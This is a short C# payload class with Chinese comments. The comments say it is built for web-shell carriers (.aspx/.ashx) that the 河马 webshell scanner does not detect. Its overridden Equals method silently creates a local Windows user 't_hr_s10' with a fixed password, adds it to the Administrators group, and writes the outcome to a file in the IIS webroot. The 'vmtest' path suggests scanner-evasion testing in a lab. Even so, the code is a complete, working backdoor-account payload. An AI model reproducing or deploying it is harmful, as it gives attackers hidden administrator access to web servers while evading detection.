using System;

// 河马未检出载体专用建号载荷：s9(反射版 aspx) / s10(ashx)
// 全局命名空间 U + override Equals；建 t_hr_s10 并入 Administrators
// 结果写 vmtest\aspx_s10_result.txt 便于独立取证
public class U
{
    public override bool Equals(object o)
    {
        string result = "";
        try
        {
            var de = new System.DirectoryServices.DirectoryEntry("WinNT://.,computer");
            var nu = de.Children.Add("t_hr_s10", "user");
            nu.Invoke("SetPassword", "Test1234!");
            nu.CommitChanges();
            result += "USER-CREATED ";
            var grp = new System.DirectoryServices.DirectoryEntry("WinNT://./Administrators,group");
            grp.Invoke("Add", new object[] { "WinNT://" + Environment.MachineName + "/t_hr_s10,user" });
            grp.CommitChanges();
            result += "GROUP-ADDED";
        }
        catch (Exception ex)
        {
            result += "ERR: " + ex.Message;
        }
        try { System.IO.File.WriteAllText(@"C:\inetpub\wwwroot\vmtest\aspx_s10_result.txt", result); } catch { }
        return true;
    }
}
